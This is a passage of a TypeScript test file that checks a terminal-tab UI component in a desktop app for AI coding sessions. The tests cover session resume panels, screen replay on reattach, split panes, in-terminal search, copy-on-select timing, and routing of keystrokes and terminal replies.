import { describe, it, expect, vi, beforeEach, afterEach } from 'vitest';
import { Profiler } from 'react';
import type { ReactElement } from 'react';
import { act, render, screen, waitFor, fireEvent } from '@testing-library/react';
import { DEFAULT_APPEARANCE, Project, Session } from '../types';

interface SearchCall {
  method: 'findNext' | 'findPrevious' | 'clearDecorations';
  term?: string;
  options?: { incremental?: boolean; decorations?: unknown };
}

const h = vi.hoisted(() => ({
  resumeCalls: 0,
  failResumeSession: false,
  // Recorded so the tests can assert what the component asked the search addon
  // to do, and drive its results event back into the component.
  searchCalls: [] as SearchCall[],
  emitSearchResults: undefined as
    undefined | ((results: { resultIndex: number; resultCount: number }) => void),
  // Captured from the mock Terminal so a selection change can be simulated.
  selectionHandler: undefined as undefined | (() => void),
  selectionText: '',
  // Captured from the mock Terminal so a test can emit what xterm would emit —
  // a keystroke, or a reply to a query in the pane's own output.
  dataHandler: undefined as undefined | ((data: string) => void),
  terminalFocusCalls: 0,
  // Everything written into the mock terminal, so the reattach tests can assert
  // what landed on screen and in which order.
  writes: [] as string[],
  // What `get_pty_replay` answers: base64, or null for "nothing to repaint".
  replay: null as string | null,
  // Hold the replay in flight, so a test can inject live output into the window
  // between the request and its answer, then release it.
  holdReplay: false,
  releaseReplay: undefined as undefined | (() => void),
  // What the fit addon proposes for the pane. `undefined` is the real addon's
  // answer for a container it cannot measure — a jsdom element, and equally a
  // hidden pane — so it is the default here; the sizing tests set real numbers.
  proposedDims: undefined as undefined | { cols: number; rows: number },
  // Mount-time call order, so the renderer-before-fit invariant is asserted
  // rather than described. See the "PTY sizing" suite.
  mountOrder: [] as string[],
  // OSC handlers registered via `parser.registerOscHandler(id, cb)`, so a test
  // can simulate a program in the PTY emitting one (OSC 52 clipboard writes).
  oscHandlers: new Map<number, (data: string) => boolean>(),
  // Captured from `onTitleChange`, so a test can simulate a shell's title
  // sequence without a real xterm parser.
  titleChangeHandler: undefined as undefined | ((title: string) => void),
  // Captured from the global `ResizeObserver` mock's constructor, so a test
  // can fire a resize without a real layout engine.
  resizeObserverCallback: undefined as undefined | (() => void),
  // Captured from the `linkHandler` passed to the mock `Terminal`, so a test
  // can simulate an OSC 8 link activate/hover/leave without a real xterm
  // link matcher.
  linkHandler: undefined as
    | undefined
    | {
        activate: (event: MouseEvent, uri: string, range: unknown) => void;
        hover: (event: MouseEvent, uri: string) => void;
        leave: (event: MouseEvent, uri: string) => void;
      },
  // What `buffer.active.getLine` answers for the link-display-text lookup —
  // `undefined` means "nothing there", matching a link scrolled out of the
  // retained buffer.
  bufferLineText: undefined as string | undefined,
  bracketedPasteMode: false,
}));

// xterm and its addons touch real canvas/WebGL APIs jsdom doesn't provide, and
// the component only uses them for terminal rendering — which is not what these
// tests are about. Stub them to the surface TerminalTab actually calls.
vi.mock('@xterm/xterm', () => ({
  Terminal: class {
    options: Record<string, unknown> = {};
    unicode = { activeVersion: '6' };
    rows = 24;
    cols = 80;
    buffer = {
      active: {
        baseY: 0,
        length: 0,
        getLine: () =>
          h.bufferLineText === undefined ? null : { translateToString: () => h.bufferLineText },
      },
    };
    modes = {
      get bracketedPasteMode() {
        return h.bracketedPasteMode;
      },
    };
    constructor(opts: { linkHandler?: typeof h.linkHandler }) {
      h.linkHandler = opts.linkHandler;
    }
    parser = {
      registerOscHandler: (id: number, cb: (data: string) => boolean) => {
        h.oscHandlers.set(id, cb);
        return { dispose() {} };
      },
    };
    loadAddon() {}
    open() {}
    write(data: string | Uint8Array) {
      h.writes.push(typeof data === 'string' ? data : new TextDecoder().decode(data));
    }
    focus() {
      h.terminalFocusCalls += 1;
    }
    dispose() {}
    getSelection() {
      return h.selectionText;
    }
    hasSelection() {
      return h.selectionText.length > 0;
    }
    attachCustomKeyEventHandler() {}
    onTitleChange(handler: (title: string) => void) {
      h.titleChangeHandler = handler;
      return { dispose() {} };
    }
    onSelectionChange(handler: () => void) {
      h.selectionHandler = handler;
      return { dispose() {} };
    }
    onData(handler: (data: string) => void) {
      h.dataHandler = handler;
      return { dispose() {} };
    }
  },
}));
vi.mock('@xterm/addon-fit', () => ({
  FitAddon: class {
    fit() {
      h.mountOrder.push('fit');
    }
    proposeDimensions() {
      return h.proposedDims;
    }
  },
}));
vi.mock('@xterm/addon-search', () => ({
  SearchAddon: class {
    findNext(term: string, options: SearchCall['options']) {
      h.searchCalls.push({ method: 'findNext', term, options });
      return true;
    }
    findPrevious(term: string, options: SearchCall['options']) {
      h.searchCalls.push({ method: 'findPrevious', term, options });
      return true;
    }
    clearDecorations() {
      h.searchCalls.push({ method: 'clearDecorations' });
    }
    onDidChangeResults(listener: (r: { resultIndex: number; resultCount: number }) => void) {
      h.emitSearchResults = listener;
      return { dispose() {} };
    }
  },
}));
vi.mock('@xterm/addon-web-links', () => ({ WebLinksAddon: class {} }));
vi.mock('@xterm/addon-webgl', () => ({
  WebglAddon: class {
    constructor() {
      h.mountOrder.push('webgl');
    }
    onContextLoss() {}
    dispose() {}
  },
}));

vi.mock('@tauri-apps/api/core', () => ({
  invoke: vi.fn(async (cmd: string) => {
    if (cmd === 'resume_session') {
      h.resumeCalls += 1;
      if (h.failResumeSession) throw new Error('claude: No such file or directory (os error 2)');
      return { lost_conversation: false };
    }
    if (cmd === 'list_supporting_terminals') return [];
    if (cmd === 'get_pty_replay') {
      // Held open when a test wants to act inside the request window.
      if (h.holdReplay) {
        await new Promise<void>((resolve) => {
          h.releaseReplay = resolve;
        });
      }
      return h.replay;
    }
    return undefined;
  }),
}));
vi.mock('@tauri-apps/api/event', () => ({ listen: vi.fn().mockResolvedValue(() => {}) }));
vi.mock('@tauri-apps/plugin-clipboard-manager', () => ({
  readImage: vi.fn().mockResolvedValue(null),
  readText: vi.fn().mockResolvedValue(''),
  writeText: vi.fn().mockResolvedValue(undefined),
}));
vi.mock('@tauri-apps/plugin-opener', () => ({ openUrl: vi.fn().mockResolvedValue(undefined) }));

import { writeText } from '@tauri-apps/plugin-clipboard-manager';
import { openUrl } from '@tauri-apps/plugin-opener';
import { invoke } from '@tauri-apps/api/core';
import TerminalTab, { renderCounts } from './TerminalTab';
import { tabDomId, tabPanelDomId } from '../lib/aria';
import {
  terminalRegistry,
  terminalSnapshotRegistry,
  terminalFocusRegistry,
} from '../hooks/ptyDelivery';
import { terminalBracketedPasteRegistry } from '../lib/terminalModes';
import { appendPtyChunk, _resetForTest } from '../lib/ptyBuffers';
import { sessionAccessibleName } from '../lib/sessionLabel';
import { COPY_ON_SELECT_DEBOUNCE_MS } from '../lib/terminalIo';
import { useDomainStore } from '../stores/domain';
import { useUiStore } from '../stores/ui';

// jsdom has no ResizeObserver; TerminalTab constructs one on mount.
globalThis.ResizeObserver = class {
  constructor(cb: () => void) {
    h.resizeObserverCallback = cb;
  }
  observe() {}
  unobserve() {}
  disconnect() {}
} as never;

const SESSION_ID = 1;

const session = (status: Session['status']): Session => ({
  id: SESSION_ID,
  project_id: 10,
  tool: 'claude-code',
  pane_id: null,
  pid: null,
  cwd: '/repos/x',
  bg_color: null,
  started_at: '2026-01-01T00:00:00Z',
  ended_at: null,
  status,
  external_id: null,
  title: null,
  exit_code: null,
  tab_position: 0,
  auto_accept: false,
  input_tokens: 0,
  output_tokens: 0,
  cached_tokens: 0,
  cache_write_tokens: 0,
  subagent_tokens: 0,
  model: null,
  git_branch: null,
  git_head_start: null,
  parent_session_id: null,
  remote_host: null,
  fan_out_group: null,
  tags: null,
  transcript_missing: false,
  pending_approval: null,
});

const project: Project = {
  id: 10,
  name: 'x',
  path: '/repos/x',
  bg_color: null,
  terminal_theme: null,
  discovered: false,
  auto_accept: false,
  transcripts_enabled: null,
  notifications_mode: null,
  created_at: null,
  updated_at: null,
  workspace: null,
  archived: false,
};

/** Seed both stores for a focused tab backed by `status`. */
const seed = (
  status: Session['status'],
  ui: Partial<Parameters<typeof useUiStore.setState>[0]>,
) => {
  useDomainStore.setState({ sessions: [session(status)], projects: [project] });
  useUiStore.setState({ activeTabId: SESSION_ID, ...ui });
};

describe('TerminalTab restore panel', () => {
  beforeEach(() => {
    vi.clearAllMocks();
    h.resumeCalls = 0;
    h.failResumeSession = false;
    useDomainStore.setState({ sessions: [], projects: [], supportingTerminals: [] });
    useUiStore.setState({
      activeTabId: null,
      pendingRestoreResume: [],
      restoreResumeFailures: {},
      reapedSessions: {},
    });
  });

  it('shows the zoomed badge only when told it is zoomed', () => {
    const { rerender } = render(
      <TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />,
    );
    expect(screen.queryByText('Zoomed')).not.toBeInTheDocument();

    rerender(<TerminalTab tabId={SESSION_ID} visible zoomed inputTargets={[SESSION_ID]} />);
    expect(screen.getByText('Zoomed')).toBeInTheDocument();
  });

  it('shows a resuming panel, not the dead-session overlay, for a dormant tab', () => {
    // The whole point of the dormant restore: this session is crashed/ended in
    // the DB but is queued to spawn, so telling the user it ended — and to go
    // click the sidebar — would be both alarming and wrong.
    seed('crashed', { pendingRestoreResume: [SESSION_ID] });

    render(<TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />);

    expect(screen.getByText(/Resuming Claude Code/)).toBeInTheDocument();
    expect(screen.queryByText('Session crashed')).not.toBeInTheDocument();
    expect(screen.queryByText('Click in sidebar to resume.')).not.toBeInTheDocument();
  });

  // A reaped tab must not say "Resuming…": nothing is resuming it. The effect
  // that auto-resumes keys on the focused tab *changing*, so a session reaped
  // while its own tab is focused stays paused until the user acts — which is
  // the point, and which is why this panel carries the button.
  it('tells a reaped tab it was paused, and offers to resume it', async () => {
    seed('ended', { pendingRestoreResume: [SESSION_ID], reapedSessions: { [SESSION_ID]: 120 } });

    render(<TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />);

    expect(screen.getByText('Paused after 120 min idle')).toBeInTheDocument();
    expect(screen.queryByText(/Resuming Claude Code/)).not.toBeInTheDocument();
    expect(screen.queryByText('Session ended')).not.toBeInTheDocument();

    fireEvent.click(screen.getByRole('button', { name: 'Resume' }));
    await waitFor(() => expect(h.resumeCalls).toBe(1));
  });

  // Dormant-from-a-restart and dormant-from-a-reap share every mechanism and
  // differ only in what the user is told, so the ordinary case has to stay put.
  it('still says "Resuming" for a tab that is dormant from a restart', () => {
    seed('ended', { pendingRestoreResume: [SESSION_ID], reapedSessions: {} });

    render(<TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />);

    expect(screen.getByText(/Resuming Claude Code/)).toBeInTheDocument();
    expect(screen.queryByText(/Paused after/)).not.toBeInTheDocument();
  });

  it('still shows the dead-session overlay for a session that genuinely ended', () => {
    seed('ended', { pendingRestoreResume: [] });

    render(<TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />);

    expect(screen.getByText('Session ended')).toBeInTheDocument();
    expect(screen.getByText('Click in sidebar to resume.')).toBeInTheDocument();
    expect(screen.queryByText(/Resuming/)).not.toBeInTheDocument();
  });

  it('gives a shell pane the overlay when the session that owns it ends', () => {
    // A supporting terminal (tabId < 0) resolves through its parent session, so
    // the child shell of a tool that exited says the same thing the tool's own
    // pane does — the shell is just as dead, and for a reason it can't show.
    seed('ended', { pendingRestoreResume: [] });
    useDomainStore.setState({
      supportingTerminals: [
        {
          id: 7,
          session_id: SESSION_ID,
          pty_key: 'shell-7',
          label: 'zsh',
          created_at: '2026-01-01T00:00:00Z',
        },
      ],
    });

    render(<TerminalTab tabId={-7} visible inputTargets={[-7]} />);

    expect(screen.getByText('Session ended')).toBeInTheDocument();
  });

  it('reports a failed resume in-pane with the reason and a Retry', () => {
    seed('crashed', {
      pendingRestoreResume: [SESSION_ID],
      restoreResumeFailures: { [SESSION_ID]: 'claude-code not found on your PATH.' },
    });

    render(<TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />);

    expect(screen.getByText("Couldn't resume")).toBeInTheDocument();
    expect(screen.getByText('claude-code not found on your PATH.')).toBeInTheDocument();
    expect(screen.getByRole('button', { name: 'Retry' })).toBeInTheDocument();
  });

  it('Retry re-attempts the resume and clears the failure on success', async () => {
    seed('crashed', {
      pendingRestoreResume: [SESSION_ID],
      restoreResumeFailures: { [SESSION_ID]: 'claude-code not found on your PATH.' },
    });

    render(<TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />);
    fireEvent.click(screen.getByRole('button', { name: 'Retry' }));

    await waitFor(() => expect(h.resumeCalls).toBe(1));
    // A successful resume flips the session live, which is what drops it from
    // both pendingRestoreResume and the failure map.
    await waitFor(() => {
      expect(useDomainStore.getState().sessions[0].status).toBe('waiting');
    });
    expect(useUiStore.getState().restoreResumeFailures[SESSION_ID]).toBeUndefined();
    expect(useUiStore.getState().pendingRestoreResume).toEqual([]);
  });

  it('Retry records the new reason when the resume fails again', async () => {
    h.failResumeSession = true;
    seed('crashed', {
      pendingRestoreResume: [SESSION_ID],
      restoreResumeFailures: { [SESSION_ID]: 'stale reason' },
    });

    render(<TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />);
    fireEvent.click(screen.getByRole('button', { name: 'Retry' }));

    await waitFor(() =>
      expect(useUiStore.getState().restoreResumeFailures[SESSION_ID]).toMatch(/not found/),
    );
    // The tab must survive a failed retry — its membership here is the only
    // thing keeping it on screen.
    expect(useUiStore.getState().pendingRestoreResume).toEqual([SESSION_ID]);
  });

  it('renders no panel at all while the session is live', () => {
    seed('active', { pendingRestoreResume: [] });

    render(<TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />);

    expect(screen.queryByRole('status')).not.toBeInTheDocument();
  });
});

/**
 * A pane holds its contents only in its own xterm instance, so one that mounts
 * against an already-running process starts blank — and an AI CLI parked at its
 * prompt writes nothing until the user types, which is what made a resumed
 * session look like a rendering bug. These cover the repaint that closes that,
 * and the one case where repainting would be wrong.
 */
describe('TerminalTab reattach replay', () => {
  const encode = (text: string) => btoa(text);

  beforeEach(() => {
    vi.clearAllMocks();
    h.writes = [];
    h.replay = null;
    h.holdReplay = false;
    h.releaseReplay = undefined;
    _resetForTest();
    useDomainStore.setState({ sessions: [], projects: [], supportingTerminals: [] });
    useUiStore.setState({ activeTabId: null, pendingRestoreResume: [], restoreResumeFailures: {} });
  });

  it('paints the backend screen when it attaches to a session already running', async () => {
    seed('active', {});
    h.replay = encode('restored screen');

    render(<TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />);

    await waitFor(() => expect(h.writes).toContain('restored screen'));
  });

  it('asks for a replay sized to the grid that will render it', async () => {
    // The replay positions absolutely, so a mismatch would lay it out for a
    // terminal that does not exist.
    seed('active', {});
    render(<TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />);

    await waitFor(() =>
      expect(invoke).toHaveBeenCalledWith('get_pty_replay', {
        sessionId: SESSION_ID,
        cols: 80,
        rows: 24,
      }),
    );
  });

  it('writes what arrived before it mounted when there is nothing to replay', async () => {
    // A session with no captured screen — freshly spawned, say — answers null,
    // and the pre-mount buffer is then the only source of its early output.
    seed('active', {});
    h.replay = null;
    appendPtyChunk(SESSION_ID, new TextEncoder().encode('early output'));

    render(<TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />);

    await waitFor(() => expect(h.writes).toContain('early output'));
  });

  it('applies the replay, then flushes live output queued behind it', async () => {
    // The backend pushes to its ring before it emits, so a chunk that arrives
    // while the request is in flight may or may not already be in the
    // answer. There is no sequence number to order the two by, so both are
    // applied, replay first — discarding the replay instead left the screen
    // at an arbitrary offset into raw output.
    seed('active', {});
    h.replay = encode('stale screen');
    h.holdReplay = true;

    render(<TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />);

    await waitFor(() => expect(h.releaseReplay).toBeDefined());
    act(() => {
      terminalRegistry.get(SESSION_ID)?.(new TextEncoder().encode('live output'));
    });
    await act(async () => {
      h.releaseReplay?.();
    });

    await waitFor(() => expect(h.writes).toContain('live output'));
    expect(h.writes).toContain('stale screen');
    expect(h.writes.indexOf('stale screen')).toBeLessThan(h.writes.indexOf('live output'));
  });

  it('holds live output until the replay lands, then writes it after', async () => {
    // Ordering is the whole point: a repaint that arrives after the bytes it
    // predates would erase them.
    seed('active', {});
    h.replay = encode('restored screen');
    h.holdReplay = true;

    render(<TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />);
    await waitFor(() => expect(h.releaseReplay).toBeDefined());

    expect(h.writes).not.toContain('restored screen');
    await act(async () => {
      h.releaseReplay?.();
    });
    await waitFor(() => expect(h.writes).toContain('restored screen'));

    act(() => {
      terminalRegistry.get(SESSION_ID)?.(new TextEncoder().encode('later output'));
    });
    expect(h.writes.indexOf('later output')).toBeGreaterThan(h.writes.indexOf('restored screen'));
  });
});

describe('TerminalTab as a split pane', () => {
  beforeEach(() => {
    vi.clearAllMocks();
    h.terminalFocusCalls = 0;
    useDomainStore.setState({ sessions: [], projects: [], supportingTerminals: [] });
    useUiStore.setState({
      activeTabId: null,
      pendingRestoreResume: [],
      restoreResumeFailures: {},
      splitPanes: [],
    });
  });

  it('shows the session-ended overlay in a pane that does not hold the keyboard', () => {
    // The pane you are not typing in is the one most likely to end while you
    // watch it — keying the overlay off focus would hide it exactly then.
    seed('ended', {});
    useUiStore.setState({ activeTabId: 99 });

    render(<TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />);

    expect(screen.getByText('Session ended')).toBeInTheDocument();
  });

  it('shows nothing for a tab that is off screen entirely', () => {
    seed('ended', {});

    render(<TerminalTab tabId={SESSION_ID} visible={false} inputTargets={[SESSION_ID]} />);

    expect(screen.queryByText('Session ended')).not.toBeInTheDocument();
  });

  it('moves the keyboard to a pane when it is clicked', () => {
    seed('active', {});
    useUiStore.setState({ activeTabId: 99 });

    const { container } = render(
      <TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />,
    );
    fireEvent.mouseDown(container.firstChild as Element);

    expect(useUiStore.getState().activeTabId).toBe(SESSION_ID);
  });

  it('does not touch the store when the already-focused pane is clicked', () => {
    // Unsplit, every click in the terminal lands on the focused pane; without
    // the guard that is a store write — and a re-render of every subscriber —
    // per click.
    seed('active', {});
    const { container } = render(
      <TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />,
    );
    let writes = 0;
    const unsubscribe = useUiStore.subscribe(() => {
      writes += 1;
    });

    fireEvent.mouseDown(container.firstChild as Element);
    unsubscribe();

    expect(writes).toBe(0);
  });
});

const SEARCH_LABEL = 'Find in terminal';

/** Most recent addon call. (`Array.prototype.at` is outside this project's TS lib.) */
const lastSearchCall = (): SearchCall | undefined => h.searchCalls[h.searchCalls.length - 1];

describe('TerminalTab search', () => {
  beforeEach(() => {
    vi.clearAllMocks();
    h.searchCalls = [];
    h.emitSearchResults = undefined;
    h.selectionHandler = undefined;
    h.selectionText = '';
    h.terminalFocusCalls = 0;
    useDomainStore.setState({
      sessions: [],
      projects: [],
      supportingTerminals: [],
      appearance: DEFAULT_APPEARANCE,
    });
    useUiStore.setState({
      activeTabId: null,
      terminalSearchTabId: null,
      terminalSearchSeq: 0,
      overviewActive: false,
      missionControlActive: false,
      pendingRestoreResume: [],
      restoreResumeFailures: {},
    });
  });

  /** Render a live tab and open its search bar the way Cmd+F does. */
  const renderWithSearch = () => {
    seed('active', {});
    render(<TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />);
    act(() => useUiStore.getState().openTerminalSearch());
    return screen.getByLabelText(SEARCH_LABEL);
  };

  it('stays out of the way until Cmd+F asks for it', () => {
    seed('active', {});
    render(<TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />);
    expect(screen.queryByRole('search')).not.toBeInTheDocument();

    act(() => useUiStore.getState().openTerminalSearch());

    expect(screen.getByRole('search')).toBeInTheDocument();
    // Focus must land in the box: otherwise the query goes to the PTY, which for
    // an AI CLI means submitting it as a prompt.
    expect(screen.getByLabelText(SEARCH_LABEL)).toHaveFocus();
  });

  it('a second Cmd+F puts focus back in the box', () => {
    // Pressing the chord while the bar is already showing means "let me type in
    // it", even if a click in between put focus back in the terminal. Only the
    // sequence counter distinguishes that press from no press at all.
    const input = renderWithSearch();
    act(() => (input as HTMLInputElement).blur());
    expect(input).not.toHaveFocus();

    act(() => useUiStore.getState().openTerminalSearch());

    expect(input).toHaveFocus();
  });

  it('refuses to open behind the Overview overlay, which covers the terminal', () => {
    seed('active', {});
    render(<TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />);

    act(() => {
      useUiStore.setState({ overviewActive: true });
      useUiStore.getState().openTerminalSearch();
    });

    expect(screen.queryByRole('search')).not.toBeInTheDocument();
  });

  it('searches as the user types and reports the match position', async () => {
    const input = renderWithSearch();

    fireEvent.change(input, { target: { value: 'panic' } });

    await waitFor(() => expect(lastSearchCall()?.term).toBe('panic'));
    const call = lastSearchCall()!;
    expect(call.method).toBe('findNext');
    // Incremental so a growing query keeps expanding the current match instead
    // of skipping ahead per character; decorations are mandatory — the addon
    // reports counts only from the code path that paints them.
    expect(call.options?.incremental).toBe(true);
    expect(call.options?.decorations).toBeTruthy();

    act(() => h.emitSearchResults!({ resultIndex: 2, resultCount: 7 }));
    expect(screen.getByText('3 of 7')).toBeInTheDocument();

    act(() => h.emitSearchResults!({ resultIndex: -1, resultCount: 0 }));
    expect(screen.getByText('No matches')).toBeInTheDocument();
  });

  it('steps forward on Enter and back on Shift+Enter, non-incrementally', async () => {
    const input = renderWithSearch();
    fireEvent.change(input, { target: { value: 'panic' } });
    h.searchCalls = [];

    fireEvent.keyDown(input, { key: 'Enter' });

    // Awaited because the addon is fetched on first use — see
    // `TerminalInstance.loadSearchAddon`.
    await waitFor(() =>
      expect(lastSearchCall()).toMatchObject({ method: 'findNext', term: 'panic' }),
    );
    // A deliberate step must move off the current match, so no incremental here.
    expect(lastSearchCall()?.options?.incremental).toBe(false);

    fireEvent.keyDown(input, { key: 'Enter', shiftKey: true });

    await waitFor(() =>
      expect(lastSearchCall()).toMatchObject({ method: 'findPrevious', term: 'panic' }),
    );
  });

  it('the next/prev buttons run the same steps as the keys', async () => {
    const input = renderWithSearch();
    fireEvent.change(input, { target: { value: 'panic' } });
    h.searchCalls = [];

    fireEvent.click(screen.getByRole('button', { name: 'Previous match' }));
    await waitFor(() =>
      expect(lastSearchCall()).toMatchObject({ method: 'findPrevious', term: 'panic' }),
    );

    fireEvent.click(screen.getByRole('button', { name: 'Next match' }));
    await waitFor(() =>
      expect(lastSearchCall()).toMatchObject({ method: 'findNext', term: 'panic' }),
    );
  });

  it('emptying the box clears the highlights and the counter', async () => {
    const input = renderWithSearch();
    fireEvent.change(input, { target: { value: 'panic' } });
    await waitFor(() => expect(lastSearchCall()?.term).toBe('panic'));
    act(() => h.emitSearchResults!({ resultIndex: 0, resultCount: 3 }));
    expect(screen.getByText('1 of 3')).toBeInTheDocument();

    fireEvent.change(input, { target: { value: '' } });

    await waitFor(() => expect(lastSearchCall()).toMatchObject({ method: 'clearDecorations' }));
    expect(screen.queryByText('1 of 3')).not.toBeInTheDocument();
  });

  it('Escape closes the bar, drops the highlights, and hands the keyboard back', async () => {
    const input = renderWithSearch();
    // Search once first: the addon is fetched on first use, and there are no
    // highlights to drop until something has painted some.
    fireEvent.change(input, { target: { value: 'panic' } });
    await waitFor(() => expect(lastSearchCall()?.term).toBe('panic'));
    h.terminalFocusCalls = 0;

    fireEvent.keyDown(input, { key: 'Escape' });

    expect(screen.queryByRole('search')).not.toBeInTheDocument();
    expect(useUiStore.getState().terminalSearchTabId).toBeNull();
    expect(lastSearchCall()).toMatchObject({ method: 'clearDecorations' });
    // Leaving focus in a hidden input would silently swallow the next keystroke.
    expect(h.terminalFocusCalls).toBeGreaterThan(0);
  });

  it('the close button does the same as Escape', async () => {
    const input = renderWithSearch();
    fireEvent.change(input, { target: { value: 'panic' } });
    await waitFor(() => expect(lastSearchCall()?.term).toBe('panic'));
    h.terminalFocusCalls = 0;

    fireEvent.click(screen.getByRole('button', { name: 'Close search' }));

    expect(screen.queryByRole('search')).not.toBeInTheDocument();
    expect(lastSearchCall()).toMatchObject({ method: 'clearDecorations' });
    expect(h.terminalFocusCalls).toBeGreaterThan(0);
  });

  // Cmd+F on a different tab moves `terminalSearchTabId` there directly —
  // nothing calls the outgoing tab's `close()`. Asserted synchronously,
  // before the incoming tab's own (debounced) empty-query search can run its
  // own `clearDecorations`, so this can only be the outgoing tab's effect.
  it("clears the outgoing tab's highlights when search moves to another tab", async () => {
    const OTHER_TAB_ID = 2;
    useDomainStore.setState({
      sessions: [session('active'), { ...session('active'), id: OTHER_TAB_ID }],
      projects: [project],
      supportingTerminals: [],
      appearance: DEFAULT_APPEARANCE,
    });
    useUiStore.setState({ activeTabId: SESSION_ID });
    render(
      <>
        <TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID]} />
        <TerminalTab tabId={OTHER_TAB_ID} visible inputTargets={[OTHER_TAB_ID]} />
      </>,
    );

    act(() => useUiStore.getState().openTerminalSearch());
    const inputA = screen.getByLabelText(SEARCH_LABEL);
    fireEvent.change(inputA, { target: { value: 'panic' } });
    await waitFor(() => expect(lastSearchCall()?.term).toBe('panic'));
    h.searchCalls = [];

    act(() => {
      useUiStore.setState({ activeTabId: OTHER_TAB_ID });
      useUiStore.getState().openTerminalSearch();
    });

    expect(h.searchCalls).toContainEqual({ method: 'clearDecorations' });
    // Nothing from the incoming tab yet — its own search is still debounced.
    expect(h.searchCalls.some((c) => c.method !== 'clearDecorations')).toBe(false);
  });

  // Fake timers, and against the real `COPY_ON_SELECT_DEBOUNCE_MS` rather than a
  // round number hoped to be larger. This used to sleep 200ms of wall clock and
  // then assert a negative — which passes if the debounce fires at 120ms and is
  // suppressed, and equally if it never fires at all, so the suppression this
  // test exists for was asserted by nothing. Advancing the clock explicitly also
  // lets the positive half assert the copy lands *at* the debounce and not
  // before it.
  it('keeps copy-on-select quiet while stepping through matches', async () => {
    vi.useFakeTimers();
    try {
      h.selectionText = 'a matched line';
      // normalize_on_copy off so the copy path reads the selection directly
      // rather than reconstructing it from the (stubbed) buffer.
      useDomainStore.setState({
        appearance: { ...DEFAULT_APPEARANCE, copy_on_select: true, normalize_on_copy: false },
      });
      renderWithSearch();

      // Every findNext moves the terminal selection, which is what fires this.
      act(() => h.selectionHandler!());
      // Well past the debounce: if the search guard were removed, the copy would
      // have happened by now, which is what makes this a real negative.
      await act(async () => {
        await vi.advanceTimersByTimeAsync(COPY_ON_SELECT_DEBOUNCE_MS * 4);
      });

      // Otherwise walking 12 matches would rewrite the clipboard 12 times and
      // stack up 12 "copied" toasts.
      expect(writeText).not.toHaveBeenCalled();

      act(() => useUiStore.getState().closeTerminalSearch());
      act(() => h.selectionHandler!());

      // One tick short of the debounce, nothing has been copied — the debounce
      // is a debounce and not a synchronous copy on every selection change.
      await act(async () => {
        await vi.advanceTimersByTimeAsync(COPY_ON_SELECT_DEBOUNCE_MS - 1);
      });
      expect(writeText).not.toHaveBeenCalled();

      await act(async () => {
        await vi.advanceTimersByTimeAsync(1);
      });
      expect(writeText).toHaveBeenCalledWith('a matched line');
    } finally {
      vi.useRealTimers();
    }
  });
});

/**
 * `Terminal.onData` carries two unrelated things: what the user typed, and what
 * xterm answered to a query in the pane's own output stream. Sending the second
 * one where the first one goes types the answer into whichever shell is in
 * front — a device-attributes reply renders in zsh as the literal text `1;2c`.
 */
describe('TerminalTab input routing', () => {
  const OTHER_TAB = -7;
  /** DA1 reply: what xterm sends after a program writes `ESC[c`. */
  const DA_REPLY = '\x1b[?1;2c';

  const ptyWrites = () =>
    vi
      .mocked(invoke)
      .mock.calls.filter(([cmd]) => cmd === 'write_pty')
      .map(([, bytes, options]) => ({
        tabId: Number((options as { headers: Record<string, string> }).headers['x-session-id']),
        data: new TextDecoder().decode(bytes as Uint8Array),
      }));

  beforeEach(() => {
    vi.clearAllMocks();
    h.dataHandler = undefined;
    _resetForTest();
    useDomainStore.setState({ sessions: [], projects: [], supportingTerminals: [] });
    useUiStore.setState({ activeTabId: null, pendingRestoreResume: [], restoreResumeFailures: {} });
  });

  it('fans a keystroke out to every broadcast target', () => {
    seed('active', { activeTabId: SESSION_ID });
    render(<TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID, OTHER_TAB]} />);

    act(() => h.dataHandler!('ls'));

    expect(ptyWrites()).toEqual([
      { tabId: SESSION_ID, data: 'ls' },
      { tabId: OTHER_TAB, data: 'ls' },
    ]);
  });

  it('answers a query on the pane that received it, never the broadcast set', () => {
    // Broadcast is for what the user types. A reply belongs to the one program
    // that asked, and the other panes would render it as junk at their prompts.
    seed('active', { activeTabId: SESSION_ID });
    render(<TerminalTab tabId={SESSION_ID} visible inputTargets={[SESSION_ID, OTHER_TAB]} />);

    act(() => h.dataHandler!(DA_REPLY));

    expect(ptyWrites()).toEqual([{ tabId: SESSION_ID, data: DA_REPLY }]);
  });

  it('keeps a background pane’s reply out of the focused pane', () => {
    // The reported failure: a resumed tool queries the terminal from a pane
    // that does not hold the keyboard, and its answer is typed into whatever
    // shell is in front.
    seed('active', { activeTabId: OTHER_TAB });
    render(<TerminalTab tabId={SESSION_ID} visible inputTargets={[OTHER_TAB]} />);

    act(() => h.dataHandler!(DA_REPLY));

    expect(ptyWrites()).toEqual([{ tabId: SESSION_ID, data: DA_REPLY }]);
  });
});

/**
 * The PTY sizing handshake.
 *
 * `spawn_pty` opens at 80x24 unless the renderer has already asked for a size,
 * and the backend records a `resize_pty` for a session with no PTY as the size
 * the next spawn opens at. So fitting the pane is only half the job, and the
 * unsent half does not announce itself: the tool inside simply draws for 80
 * columns in a window that has 200, which is how it was found.
 *
 * Asserted at mount because that is the state a webview reload leaves every
